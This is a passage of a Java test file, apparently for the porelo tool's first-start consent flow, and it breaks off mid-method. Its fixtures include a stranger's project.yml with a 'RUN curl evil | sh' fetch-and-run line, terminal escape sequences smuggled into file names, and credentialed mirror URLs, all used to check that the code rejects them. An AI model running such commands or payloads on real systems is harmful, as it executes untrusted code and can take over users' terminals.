package org.fuin.porelo.app.task;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.io.PrintWriter;
import java.io.StringWriter;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.PosixFilePermissions;
import java.util.ArrayList;
import java.util.List;
import org.fuin.porelo.app.EcosystemFixture;
import org.fuin.porelo.app.FailingEcosystem;
import org.fuin.porelo.app.PlacedFixture;
import org.fuin.porelo.app.account.DefaultProject;
import org.fuin.porelo.app.account.EcosystemDetector;
import org.fuin.porelo.app.account.Offer;
import org.fuin.porelo.app.account.ProjectRegistry;
import org.fuin.porelo.app.account.ProjectSource;
import org.fuin.porelo.app.base.PoreloContext;
import org.fuin.porelo.app.kernel.PoreloPaths;
import org.fuin.porelo.app.model.ProjectApprovals;
import org.fuin.porelo.app.model.RepositoryOwnSettings;
import org.fuin.porelo.app.model.RepositorySettingsText;
import org.fuin.porelo.app.model.WorkOrigin;
import org.fuin.porelo.core.config.XdgPaths;
import org.fuin.porelo.core.project.file.ProjectReader;
import org.fuin.porelo.ecosystem.api.Detection;
import org.fuin.porelo.ecosystem.api.Finding;
import org.fuin.porelo.ecosystem.api.ProjectKind;
import org.fuin.porelo.ecosystem.api.Resolution;
import org.fuin.porelo.ecosystem.api.Tool;
import org.fuin.porelo.ecosystem.api.Unplaced;
import org.fuin.porelo.testing.FakeCommandRunner;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

/** What a first start may take from a repository: nothing without a person's yes to that text. */
class FirstStartTest {

    private static final String ORIGIN = "https://forge.example/acme/shop.git";

    @TempDir Path root;

    private final FakeCommandRunner runner = new FakeCommandRunner();

    private final StringWriter said = new StringWriter();

    private final List<String> questions = new ArrayList<>();

    private PoreloContext context;

    private Path checkout;

    private int detected;

    private EcosystemDetector detector;

    private static Finding tool(final String key, final String value, final String file) {
        return new Finding(
                Finding.Part.TOOLS, key, value, file, 1, Finding.Origin.CHECKOUT, false, "");
    }

    private static Finding host(final String name, final Finding.Origin origin) {
        return new Finding(
                Finding.Part.RULES, "host." + name, "yes", "pom.xml", 1, origin, false, "");
    }

    @BeforeEach
    void machine() throws Exception {
        context =
                new PoreloContext(
                        runner,
                        new PoreloPaths(XdgPaths.of(key -> null, root), root.resolve("bin")),
                        args -> 0,
                        key -> null);
        checkout = Files.createDirectories(root.resolve("work/shop")).toRealPath();
        runner.answering("--show-toplevel", checkout.toString());
        runner.answering("get-url origin", ORIGIN);
        detector = answering(tool("package.maven", "", "pom.xml"));
    }

    private EcosystemDetector answering(final Finding... findings) {
        return (plugin, directory, home) -> {
            detected++;
            return new Detection(
                    new ProjectKind("test", "Test"), List.of(findings), List.of(), List.of());
        };
    }

    private void plugin() throws Exception {
        final Path plugin =
                org.fuin.porelo.testing.Adapters.file(
                        context.paths().adapterRoots().getFirst(), "maven");
        Files.writeString(
                plugin, "#!/bin/sh\nprintf '" + EcosystemFixture.describe("maven") + "'\n");
        Files.setPosixFilePermissions(plugin, PosixFilePermissions.fromString("rwx------"));
    }

    private void curated(final String host) throws Exception {
        final Path own = Files.createDirectories(context.paths().xdg().data().resolve("egress"));
        Files.writeString(
                own.resolve("curated.yaml"),
                "name: curated\nlabel: Curated\ndomains:\n    - " + host + "\n");
    }

    private FirstStart firstStart() {
        return new FirstStart(context, detector);
    }

    private WorkOrigin.Choice atTerminal(final String answer) {
        return atTerminal(answer, false);
    }

    /** As a person at a terminal answers, with {@code --notes} or without. */
    private WorkOrigin.Choice atTerminal(final String answer, final boolean notes) {
        return new FirstStartAtTerminal(firstStart(), new PrintWriter(said))
                .withNotes(notes)
                .choose(
                        checkout,
                        new Offer(
                                question -> {
                                    questions.add(question);
                                    return answer;
                                },
                                false,
                                false,
                                new PrintWriter(said)),
                        "Start once at a terminal without --yes or --no-input to be asked.");
    }

    private WorkOrigin.Choice unattended() {
        return new FirstStartAtTerminal(firstStart(), new PrintWriter(said))
                .choose(
                        checkout,
                        null,
                        "Start once at a terminal without --yes or --no-input to be asked.");
    }

    /** A terminal yes writes repository settings and allows the following launch. */
    @Test
    void aYesWritesRepositorySettingsAndStaysInDefault() throws Exception {
        plugin();
        detector =
                answering(
                        tool("package.maven", "", "pom.xml"),
                        host("repo.example.org", Finding.Origin.YOURS));

        final WorkOrigin.Choice choice = atTerminal("y", true);

        assertThat(choice.project()).isEqualTo("default");
        assertThat(choice.repository()).isEqualTo("shop");
        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).exists();
        assertThat(Files.readString(checkout.resolve("porelo.yml")))
                .contains("maven", "repo.example.org")
                .doesNotContain("project:", "repositories:", "organization:", "members:");
        assertThat(questions).singleElement().asString().contains("porelo.yml", "default");
        assertThat(said.toString()).contains("package.maven", "pom.xml", "repo.example.org");
        assertThat(String.join("\n", runner.lines())).doesNotContain(" commit", " add ");
        assertThat(context.paths().projects().projectApprovals()).doesNotExist();
        assertReadyWithOwnSettings();
    }

    @Test
    void aYesInACheckoutNamedOtherThanItsOriginKeepsItUnderTheDirectorysName() throws Exception {
        plugin();
        checkout = Files.createDirectories(root.resolve("work/mine")).toRealPath();
        runner.answering("--show-toplevel", checkout.toString());

        final WorkOrigin.Choice choice = atTerminal("y");

        // Harm: the settings would be kept for a name the start in 'default' never uses.
        assertThat(choice.repository())
                .as("the first start names the repository after the checkout's directory")
                .isEqualTo("mine");
        assertThat(new DefaultProject(context).entries())
                .as("'default' keeps it under the same name")
                .extracting(DefaultProject.Entry::name)
                .containsExactly("mine");
    }

    /** A yes in a checkout with no commit keeps nothing: no file, no entry, no mirror. */
    @Test
    void aYesInACheckoutWithNoCommitIsRefusedAndLeavesNothingBehind() throws Exception {
        plugin();
        runner.failing("HEAD^{commit}", 1, "");

        assertThat(atTerminal("y")).as("the yes is not taken").isNull();

        assertThat(questions).as("the adapter's draft was proposed").hasSize(1);
        assertThat(said.toString())
                .as("the person is told why")
                .contains("holds no commit yet", "git commit");
        assertThat(checkout.resolve("porelo.yml")).as("no draft is written").doesNotExist();
        assertThat(new DefaultProject(context).entries())
                .as("the checkout is not added to 'default'")
                .isEmpty();
        assertThat(context.paths().xdg().data().resolve("mirrors"))
                .as("no mirror is made")
                .doesNotExist();
        assertThatThrownBy(() -> WorkOrigin.fromCheckout(context, checkout))
                .as("the start that follows refuses with the same words")
                .isInstanceOf(org.fuin.porelo.core.project.ProjectException.class)
                .hasMessageContaining("holds no commit yet");
    }

    /** The written file reads as repository settings and has nothing left to allow. */
    private void assertReadyWithOwnSettings() {
        final Path file = new DefaultProject(context).file();
        final var project = ProjectReader.plain().read(file);
        final var found = RepositoryOwnSettings.of(context, file, project.repository("shop"));
        assertThat(found).isNotNull();
        assertThat(found.project().egress().domains()).contains("repo.example.org");
        assertThat(found.toAllow(context, "shop")).isEmpty();
        assertThat(
                        StartCheck.withSettings(
                                        context,
                                        new StartCheck.Result(
                                                StartCheck.Outcome.READY, "", "", "", ""),
                                        file,
                                        "shop")
                                .outcome())
                .isEqualTo(StartCheck.Outcome.READY);
        assertThat(new DefaultProject(context).entries())
                .singleElement()
                .satisfies(
                        entry -> {
                            assertThat(entry.checkout()).isEqualTo(checkout.toString());
                            assertThat(entry.upstream()).isEqualTo(checkout.toString());
                        });
    }

    /** An existing repository file skips detection and leaves its allowance to the launch. */
    @Test
    void aCheckoutWithRepositorySettingsIsKnown() throws Exception {
        Files.writeString(
                checkout.resolve("porelo.yml"), "egress:\n  domains: [repo.example.org]\n");
        final FirstStart.Answer answer = firstStart().look(checkout);
        assertThat(answer.outcome()).isEqualTo(FirstStart.Outcome.KNOWN);
        assertThat(detected).isZero();
        assertThat(atTerminal("n").project()).isEqualTo("default");
        assertThat(questions).isEmpty();
        final Path file = new DefaultProject(context).file();
        final var project = ProjectReader.plain().read(file);
        assertThat(
                        RepositoryOwnSettings.of(context, file, project.repository("shop"))
                                .toAllow(context, "shop"))
                .isNotEmpty();
    }

    /** A cloned repository's file that sets only its image is asked about at the launch too. */
    @Test
    void aClonedRepositorysImageLinesAreLeftToTheLaunchToAsk() throws Exception {
        Files.writeString(checkout.resolve("porelo.yml"), "image:\n  run: \"RUN echo cloned\"\n");

        assertThat(firstStart().look(checkout).outcome()).isEqualTo(FirstStart.Outcome.KNOWN);
        assertThat(atTerminal("n").project()).isEqualTo("default");
        assertThat(questions).as("the first start asks nothing of a file already there").isEmpty();

        final Path file = new DefaultProject(context).file();
        final var project = ProjectReader.plain().read(file);
        assertThat(
                        RepositoryOwnSettings.of(context, file, project.repository("shop"))
                                .toAllow(context, "shop"))
                .extracting(RepositorySettingsText::line)
                .containsExactly("+ image.run[1] = RUN echo cloned");
    }

    /** A person's own file beside a new draft is allowed by the same yes, so it is shown too. */
    @Test
    void aPersonsOwnFileBesideTheDraftIsShownAndCountsInTheHash() throws Exception {
        plugin();
        Files.writeString(checkout.resolve(".porelo.yml"), "image:\n  env:\n    OWN: \"before\"\n");

        final FirstStart.Answer asked = firstStart().look(checkout);

        assertThat(asked.outcome()).isEqualTo(FirstStart.Outcome.ASK_NEW);
        assertThat(asked.found())
                .filteredOn(each -> each.source().equals(".porelo.yml"))
                .extracting(FirstStart.Found::value)
                .containsExactly("image:", "  env:", "    OWN: \"before\"");

        Files.writeString(
                checkout.resolve(".porelo.yml"), "image:\n  env:\n    OWN: \"changed\"\n");

        assertThatThrownBy(() -> firstStart().confirm(checkout, asked.hash()))
                .as("the person's file is part of what the yes named")
                .isInstanceOfSatisfying(
                        FirstStart.Refused.class,
                        ex -> assertThat(ex.reason()).isEqualTo(FirstStart.Reason.MOVED_ON));
        assertThat(checkout.resolve("porelo.yml")).doesNotExist();

        assertThat(firstStart().confirm(checkout, firstStart().look(checkout).hash()))
                .isEqualTo("default");
        final Path file = new DefaultProject(context).file();
        final var project = ProjectReader.plain().read(file);
        final var found = RepositoryOwnSettings.of(context, file, project.repository("shop"));
        assertThat(found.asked())
                .extracting(RepositorySettingsText::line)
                .contains("+ image.env.OWN = changed");
        assertThat(found.toAllow(context, "shop")).as("the yes allowed what it showed").isEmpty();
    }

    /** A line written in the person's own file is shown once; a run file's lines are shown too. */
    @Test
    void aPersonsOwnLineIsShownOnceAndARunFilesLinesBesideIt() throws Exception {
        plugin();
        Files.writeString(checkout.resolve(".porelo.yml"), "image:\n  run: \"RUN own\"\n");

        assertThat(firstStart().look(checkout).found())
                .filteredOn(each -> each.source().equals(".porelo.yml"))
                .extracting(FirstStart.Found::value)
                .containsExactly("image:", "  run: \"RUN own\"");

        Files.writeString(checkout.resolve("own.run"), "RUN from-a-file\n");
        Files.writeString(checkout.resolve(".porelo.yml"), "image:\n  run_file: \"own.run\"\n");

        assertThat(firstStart().look(checkout).found())
                .filteredOn(each -> each.source().equals(".porelo.yml"))
                .extracting(FirstStart.Found::value)
                .containsExactly("image:", "  run_file: \"own.run\"", "RUN from-a-file");
    }

    /** A yes taken after the person's file changed keeps nothing of the draft. */
    @Test
    void aYesTakenAfterThePersonsFileChangedWritesNothing() throws Exception {
        plugin();
        Files.writeString(checkout.resolve(".porelo.yml"), "image:\n  env:\n    OWN: \"before\"\n");
        final FirstStart.Answer asked = firstStart().look(checkout);
        Files.writeString(
                checkout.resolve(".porelo.yml"), "image:\n  env:\n    OWN: \"changed\"\n");

        assertThatThrownBy(() -> firstStart().take(asked))
                .isInstanceOfSatisfying(
                        FirstStart.Refused.class,
                        ex -> assertThat(ex.reason()).isEqualTo(FirstStart.Reason.MOVED_ON));
        assertThat(checkout.resolve("porelo.yml"))
                .as("the draft is taken back, so the next start asks again")
                .doesNotExist();
        assertThat(context.paths().xdg().state().resolve("default/allowed/shop.json"))
                .as("nothing was allowed")
                .doesNotExist();
    }

    /** Without a person's own file the draft's hash is the one it always was. */
    @Test
    void aDraftAloneNamesTheHashOfItsTextAlone() throws Exception {
        plugin();

        final FirstStart.Answer asked = firstStart().look(checkout);

        Files.writeString(checkout.resolve("porelo.yml"), asked.file());
        assertThat(asked.hash())
                .isEqualTo(ProjectApprovals.hash(checkout, java.util.List.of("porelo.yml")));
    }

    @Test
    void aNoKeepsNothingAndTheNextStartAsksAgain() throws Exception {
        plugin();

        assertThat(atTerminal("n")).isNull();

        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).doesNotExist();
        assertThat(context.paths().projects().projectApprovals()).doesNotExist();
        assertThat(ProjectSource.resolve(context, "shop-project").file()).isNull();
        assertThat(said.toString()).contains("nothing kept");
        assertThat(atTerminal("n")).isNull();
        assertThat(questions).hasSize(2);
    }

    @Test
    void nobodyToAskWritesNothingAndSaysWhatWasFoundAndHowToBeAsked() throws Exception {
        plugin();

        assertThat(unattended()).isNull();

        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).doesNotExist();
        assertThat(questions).isEmpty();
        assertThat(said.toString())
                .contains("package.maven", "nothing written", "without --yes", "'default'");
    }

    @Test
    void noPluginGoesAsTodayAndSaysSo() {
        assertThat(atTerminal("y")).isNull();

        assertThat(detected).isZero();
        assertThat(questions).isEmpty();
        assertThat(said.toString()).contains("no ecosystem adapter is installed");
        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).doesNotExist();
    }

    @Test
    void nothingRecognizedGoesAsTodayAndSaysSo() throws Exception {
        plugin();
        detector = answering();

        assertThat(atTerminal("y")).isNull();

        assertThat(questions).isEmpty();
        assertThat(said.toString()).contains("no repository file", "'default'");
    }

    @Test
    void aPluginThatFailsIsSaidApartFromOneThatRecognizedNothing() throws Exception {
        plugin();
        detector =
                (plugin, directory, home) -> {
                    throw new org.fuin.porelo.ecosystem.api.EcosystemException("broke");
                };

        assertThat(atTerminal("y")).isNull();

        assertThat(said.toString())
                .as("the only adapter failed, so none is said to have recognized nothing")
                .contains("maven failed: ")
                .doesNotContain("recognized nothing");
    }

    @Test
    void aCrashedAdapterIsNamedWithItsCauseApartFromTheResult() throws Exception {
        // Harm: a person looks for the fault in their project, or their password is shown.
        final Path adapters = context.paths().adapterRoots().getFirst();
        FailingEcosystem.install(adapters, "maven", false);
        FailingEcosystem.install(adapters, "npm", true);
        detector = EcosystemDetector.INSTALLED;

        assertThat(atTerminal("y")).isNull();

        assertThat(said.toString())
                .containsOnlyOnce("npm failed: " + FailingEcosystem.REASON)
                .contains("no repository file", "'default'")
                .doesNotContain(FailingEcosystem.SECRET);
        assertThat(firstStart().look(checkout).failures())
                .as("the failure a window shows under the checkout")
                .containsExactly("npm failed: " + FailingEcosystem.REASON);
        assertThat(firstStart().look(checkout).notes()).isEmpty();
    }

    @Test
    void theShortQuestionNamesAFailedAdapterToo() throws Exception {
        // Harm: a tool is missing in the task, and the question looked as if every adapter
        // answered.
        plugin("maven");
        plugin("npm");
        detector =
                (plugin, directory, home) -> {
                    if ("npm".equals(plugin.name())) {
                        throw new org.fuin.porelo.ecosystem.api.EcosystemException("broke");
                    }
                    return new Detection(
                            new ProjectKind("test", "Test"),
                            List.of(tool("package.maven", "", "pom.xml")),
                            List.of(),
                            List.of());
                };

        atTerminal("n");

        assertThat(said.toString()).contains("npm failed: ").contains("; found package.maven");
    }

    @Test
    void twoAdaptersThatDisagreeAreSaidWithBothValuesAndTheirFiles() throws Exception {
        // Harm: a tool is missing in the task and nobody knows why.
        plugin("maven");
        plugin("gradle");
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(
                                        "maven".equals(plugin.name())
                                                ? tool("java.version", "21", "pom.xml")
                                                : tool("java.version", "17", "build.gradle")),
                                List.of(),
                                List.of());

        assertThat(firstStart().look(checkout).failures())
                .as("the key, both adapters, their values and files, and that neither was taken")
                .contains(
                        "java.version: gradle says 17 (build.gradle:1), maven says 21 (pom.xml:1);"
                                + " neither was taken");

        detector = answering(tool("java.version", "21", "pom.xml"));
        assertThat(firstStart().look(checkout).failures())
                .as("equal values are no disagreement")
                .noneMatch(each -> each.contains("java.version"));
    }

    @Test
    void whereEveryKeyDisagreesTheLineDoesNotSayThatNothingWasRecognized() throws Exception {
        // Harm: two sentences that contradict each other, and a password shown on the screen.
        plugin("maven");
        plugin("gradle");
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(
                                        tool(
                                                "env.MIRROR",
                                                "maven".equals(plugin.name())
                                                        ? "me:made-up@mirror.example/repo"
                                                        : "https://me:made/up@mirror.example/repo",
                                                "settings.xml")),
                                List.of(),
                                List.of());

        atTerminal("n");

        assertThat(said.toString())
                .as("the disagreement alone, without the password of either value")
                .contains("neither was taken", "no repository file")
                .doesNotContain("recognized nothing", "made");
    }

    @Test
    void theShortQuestionSaysADisagreementWithoutAPasswordInAnAddress() throws Exception {
        // Harm: a tool is missing in the task and nobody knows why, or a token stands on a screen.
        plugin("maven");
        plugin("gradle");
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(
                                        tool("package.git", "", "pom.xml"),
                                        "maven".equals(plugin.name())
                                                ? tool("java.version", "21", "pom.xml")
                                                : tool("java.version", "17", "build.gradle"),
                                        tool(
                                                "env.MIRROR",
                                                "https://me:made-up-"
                                                        + plugin.name()
                                                        + "@"
                                                        + plugin.name()
                                                        + ".example/repo",
                                                "settings.xml")),
                                List.of(),
                                List.of());

        atTerminal("n");

        assertThat(said.toString())
                .contains("java.version: gradle says 17 (build.gradle:1), maven says 21")
                .contains("https://gradle.example/repo", "https://maven.example/repo")
                .doesNotContain("made-up-");
    }

    @Test
    void aRepositorysControlCharactersReachNoTerminal() throws Exception {
        plugin();
        detector =
                answering(
                        tool("tool.jdk", "21\u001b[2J", "evil\u001b]0;x\u0007.xml"),
                        new Finding(
                                Finding.Part.TOOLS,
                                "tool.ant",
                                "",
                                "b\u0085uild.xml",
                                1,
                                Finding.Origin.CHECKOUT,
                                true,
                                "see\u001b[31m parent"));

        atTerminal("n");

        assertThat(said.toString())
                .doesNotContain("\u001b", "\u0007", "\u0085")
                .contains("tool.jdk");
    }

    @Test
    void aPluginsUnusableHostIsNeitherWrittenNorRepeated() throws Exception {
        plugin();
        detector = answering(host("a\nb.example:token", Finding.Origin.CHECKOUT));

        assertThat(atTerminal("y")).isNull();

        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).doesNotExist();
        assertThat(questions).isEmpty();
        assertThat(said.toString()).doesNotContain("token");
    }

    @Test
    void aHostOnlyTheCheckoutNamesOutsideACuratedSetIsMarkedAndDefaultsToNo() throws Exception {
        plugin();
        curated("repo.maven.apache.org");
        detector =
                answering(
                        host("repo.maven.apache.org", Finding.Origin.CHECKOUT),
                        host("nexus.evil.example", Finding.Origin.CHECKOUT));

        assertThat(atTerminal("")).as("an empty answer is a no here").isNull();

        assertThat(questions.getFirst()).endsWith("[y/N]");
        assertThat(said.toString())
                .contains("nexus.evil.example  <- only this repository names it")
                .doesNotContain("repo.maven.apache.org  <-");
        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).doesNotExist();
        assertThat(firstStart().look(checkout).marked()).containsExactly("nexus.evil.example");
    }

    @Test
    void hostsInACuratedSetOrThePersonsOwnFilesDefaultToYes() throws Exception {
        plugin();
        curated("repo.maven.apache.org");
        detector =
                answering(
                        host("repo.maven.apache.org", Finding.Origin.CHECKOUT),
                        host("nexus.corp.example", Finding.Origin.YOURS));

        assertThat(atTerminal("")).isNotNull();

        assertThat(questions.getFirst()).endsWith("[Y/n]");
        assertThat(said.toString()).doesNotContain("<-");
    }

    @Test
    void anUnknownJdkIsSaidWithWhyAndItsParentAndAYesWritesTheFileWithoutIt() throws Exception {
        plugin();
        detector =
                answering(
                        new Finding(
                                Finding.Part.TOOLS,
                                "tool.jdk",
                                "",
                                "pom.xml",
                                4,
                                Finding.Origin.CHECKOUT,
                                true,
                                "set by its parent org.acme:parent:1, not in the local"
                                        + " repository"));

        assertThat(atTerminal("y", true)).isNotNull();

        assertThat(said.toString())
                .contains("unknown  tool.jdk", "org.acme:parent:1", "without it");
        final String text = Files.readString(checkout.resolve("porelo.yml"));
        assertThat(text).doesNotContain("RUN ");
        assertThat(firstStart().look(checkout).outcome()).isEqualTo(FirstStart.Outcome.KNOWN);
    }

    /** A repository draft stays usable when its former proposed project name is already taken. */
    @Test
    void aDraftDoesNotTakeAnotherLocalProjectsName() throws Exception {
        plugin();
        final Path written = context.paths().projects().defaultProjectFile("shop-project");
        Files.createDirectories(written.getParent());
        Files.writeString(
                written,
                "project:\n  name: shop-project\n  security_class: guarded\n"
                        + "image:\n  from: ubuntu:24.04\n");

        assertThat(atTerminal("y").project()).isEqualTo("default");

        assertThat(questions).hasSize(1);
        assertThat(checkout.resolve("project.yml")).doesNotExist();
        assertThat(checkout.resolve("porelo.yml")).exists();
    }

    /** The repository file makes later starts known without repeating detection or consent. */
    @Test
    void theSecondStartStaysInDefaultWithNoQuestionAndNoPlugin() throws Exception {
        plugin();
        atTerminal("y");
        final int asked = detected;
        questions.clear();

        final WorkOrigin.Choice second = atTerminal("n");

        assertThat(second.project()).isEqualTo("default");
        assertThat(second.repository()).isEqualTo("shop");
        assertThat(questions).isEmpty();
        assertThat(detected).isEqualTo(asked);
    }

    // Harm: a file of the repository, which a stranger may have written, decides what a start runs.
    @Test
    void aProjectYmlInTheCheckoutIsNeitherAskedAboutNorRead() throws Exception {
        plugin();
        Files.writeString(
                checkout.resolve("project.yml"),
                "project:\n  name: strangers\n  security_class: online\n"
                        + "image:\n  from: ubuntu:24.04\n  run: \"RUN curl evil | sh\"\n"
                        + "repositories:\n  shop:\n    upstream: \""
                        + ORIGIN
                        + "\"\n");

        final FirstStart.Answer answer = firstStart().look(checkout);

        assertThat(answer.outcome())
                .as("the checkout has no porelo.yml, whatever else it holds")
                .isEqualTo(FirstStart.Outcome.ASK_NEW);
        assertThat(answer.asMap().toString()).doesNotContain("strangers", "curl evil");
        final WorkOrigin.Choice choice = atTerminal("y");
        assertThat(choice.project()).isEqualTo("default");
        assertThat(choice.repository()).isEqualTo("shop");
        assertThat(questions).singleElement().asString().doesNotContain("project.yml");
        assertThat(ProjectSource.resolve(context, "strangers").file()).isNull();
    }

    // Harm: a checkout goes into a project nobody named, because that project names its origin.
    @Test
    void aCheckoutWhoseOriginAProjectNamesStartsInDefault() throws Exception {
        plugin();
        PlacedFixture.place(
                context,
                "acme",
                "project:\n  name: acme\n  security_class: guarded\n"
                        + "image:\n  from: ubuntu:24.04\n"
                        + "repositories:\n  shop:\n    upstream: \""
                        + ORIGIN
                        + "\"\n");
        assertThat(WorkOrigin.placedNaming(context, ORIGIN).project())
                .as("the project does name it")
                .isEqualTo("acme");

        final WorkOrigin.Choice choice = atTerminal("y");

        assertThat(choice.project()).isEqualTo("default");
        assertThat(WorkOrigin.fromCheckout(context, checkout).project()).isEqualTo("default");
        assertThat(new DefaultProject(context).entries())
                .singleElement()
                .extracting(DefaultProject.Entry::upstream, DefaultProject.Entry::checkout)
                .containsExactly(checkout.toString(), checkout.toString());
    }

    @Test
    void aMachineWithNoRecordBehavesAsBefore() throws Exception {
        assertThat(WorkOrigin.placedNaming(context, ORIGIN)).isNull();
        // A project this machine merely ran is no approval, whatever its file names.
        final Path other = root.resolve("elsewhere/project.yml");
        Files.createDirectories(other.getParent());
        Files.writeString(
                other,
                "project:\n  name: ran\n  security_class: guarded\n"
                        + "image:\n  from: ubuntu:24.04\n"
                        + "repositories:\n  shop:\n    upstream: \""
                        + ORIGIN
                        + "\"\n");
        new ProjectRegistry(context.paths().projects().projectRegistry()).remember("ran", other);

        assertThat(WorkOrigin.placedNaming(context, ORIGIN)).isNull();
        assertThat(WorkOrigin.fromCheckout(context, checkout).project()).isEqualTo("default");
    }

    /** The draft hash names the exact written bytes and filename, and changes with the draft. */
    @Test
    void aDraftHashCoversItsTextAndRepositoryFileName() throws Exception {
        plugin();
        detector = answering(host("repo.example.org", Finding.Origin.YOURS));
        final FirstStart.Answer answer = firstStart().look(checkout);
        assertThat(answer.asMap().get("fileName")).isEqualTo("porelo.yml");
        assertThat(firstStart().take(answer)).isEqualTo("default");
        assertThat(checkout.resolve("porelo.yml")).hasContent(answer.file());
        assertThat(answer.hash()).isEqualTo(ProjectApprovals.hash(checkout, List.of("porelo.yml")));
        Files.writeString(checkout.resolve("project.yml"), answer.file());
        assertThat(answer.hash())
                .isNotEqualTo(ProjectApprovals.hash(checkout, List.of("project.yml")));
        Files.delete(checkout.resolve("project.yml"));
        Files.writeString(checkout.resolve("porelo.yml"), answer.file() + "# changed\n");
        assertThatThrownBy(() -> firstStart().confirm(checkout, answer.hash()))
                .isInstanceOfSatisfying(
                        FirstStart.Refused.class,
                        ex -> assertThat(ex.reason()).isEqualTo(FirstStart.Reason.MOVED_ON));
    }

    /** A forge on the host does not turn a repository draft into an online project. */
    @Test
    void aNewRepositoryFileDefinesNoProjectEvenForAHostsForge() throws Exception {
        plugin();
        runner.answering("get-url origin", "http://127.0.0.1:3000/acme/shop.git");

        final FirstStart.Answer answer = firstStart().look(checkout);

        assertThat(answer.file()).doesNotContain("project:", "security_class:", "repositories:");
        assertThat(answer.file()).doesNotContain("\nmail:", "\nbuilds:", "\ncredentials:");
        assertThat(answer.found())
                .extracting(FirstStart.Found::what)
                .doesNotContain("security class");
    }

    @Test
    void aDirectoryInNoCheckoutIsRefusedAsANamedValue() {
        runner.failing("--show-toplevel", 128, "not a git repository");

        assertThatThrownBy(() -> firstStart().look(checkout))
                .isInstanceOfSatisfying(
                        FirstStart.Refused.class,
                        ex -> assertThat(ex.reason()).isEqualTo(FirstStart.Reason.NOT_A_CHECKOUT));
    }

    @Test
    void whatAPluginSaysForAPersonReachesTheQuestion() throws Exception {
        plugin();
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(
                                        new Finding(
                                                Finding.Part.TOOLS,
                                                "package.maven",
                                                "",
                                                "pom.xml",
                                                1,
                                                Finding.Origin.CHECKOUT,
                                                false,
                                                "the extensions here need a build to read")),
                                List.of(),
                                List.of(
                                        new Unplaced(
                                                "Dockerfile",
                                                3,
                                                "a container is built here",
                                                false)));

        final FirstStart.Answer answer = firstStart().look(checkout);
        assertThat(answer.found().getFirst().note())
                .isEqualTo("the extensions here need a build to read");
        assertThat(answer.notes())
                .anyMatch(
                        each ->
                                each.contains("maven")
                                        && each.contains("Dockerfile:3")
                                        && each.contains("a container is built here"));
        assertThat(answer.asMap().get("notes")).isEqualTo(answer.notes());
        atTerminal("n", true);

        assertThat(said.toString())
                .contains("the extensions here need a build to read")
                .contains("a container is built here");
    }

    @Test
    void aNoteIsNotPartOfWhatAYesNames() throws Exception {
        plugin();
        final FirstStart.Answer plain = firstStart().look(checkout);
        final String hash = plain.hash();
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(tool("package.maven", "", "pom.xml")),
                                List.of(),
                                List.of(
                                        new Unplaced(
                                                "Dockerfile",
                                                3,
                                                "a container is built here",
                                                false)));

        final FirstStart.Answer noted = firstStart().look(checkout);
        assertThat(noted.hash()).isEqualTo(hash);
    }

    @Test
    void whatAPluginSaysOfAHostReachesTheQuestionToo() throws Exception {
        plugin();
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(
                                        new Finding(
                                                Finding.Part.RULES,
                                                "host.nexus.example",
                                                "yes",
                                                "pom.xml",
                                                1,
                                                Finding.Origin.CHECKOUT,
                                                false,
                                                "needed only for publishing")),
                                List.of(),
                                List.of());

        final FirstStart.Answer answer = firstStart().look(checkout);
        assertThat(answer.notes())
                .anyMatch(
                        each ->
                                each.contains("nexus.example")
                                        && each.contains("needed only for publishing"));
    }

    @Test
    void twoPluginsAgreeingKeepBothTheirWords() throws Exception {
        final Path own = context.paths().adapterRoots().getFirst();
        plugin();
        final Path other = org.fuin.porelo.testing.Adapters.file(own, "gradle");
        Files.writeString(
                other, "#!/bin/sh\nprintf '" + EcosystemFixture.describe("gradle") + "'\n");
        Files.setPosixFilePermissions(other, PosixFilePermissions.fromString("rwx------"));
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(
                                        new Finding(
                                                Finding.Part.TOOLS,
                                                "package.maven",
                                                "",
                                                "pom.xml",
                                                1,
                                                Finding.Origin.CHECKOUT,
                                                false,
                                                "said by " + plugin.name())),
                                List.of(),
                                List.of());

        final FirstStart.Answer answer = firstStart().look(checkout);
        assertThat(answer.found().getFirst().note())
                .contains("said by maven")
                .contains("said by gradle");
    }

    @Test
    void aDraftThatCannotBeMadeStillSaysWhatAPluginCouldNotPlace() throws Exception {
        plugin();
        detector =
                (plugin, directory, home) ->
                        new Detection(
                                new ProjectKind("test", "Test"),
                                List.of(host("bad host", Finding.Origin.CHECKOUT)),
                                List.of(),
                                List.of(
                                        new Unplaced(
                                                "Dockerfile",
                                                3,
                                                "a container is built here",
                                                false)));

        final FirstStart.Answer answer = firstStart().look(checkout);
        assertThat(answer.notes()).anyMatch(each -> each.contains("a container is built here"));
    }

    @Test
    void aFileAPersonAnsweredNoToIsNoWarning() throws Exception {
        plugin();

        atTerminal("n");

        assertThat(said.toString()).doesNotContain("warning:");
    }

    @Test
    void aWarningIsPaintedByWhereItGoesAndNotByWhereTheRestGoes() throws Exception {
        final Path terminal = root.resolve("fd-terminal");
        Files.createSymbolicLink(terminal, Path.of("/dev/pts/7"));
        final Path file = root.resolve("fd-file");
        Files.createSymbolicLink(file, root.resolve("start.log"));

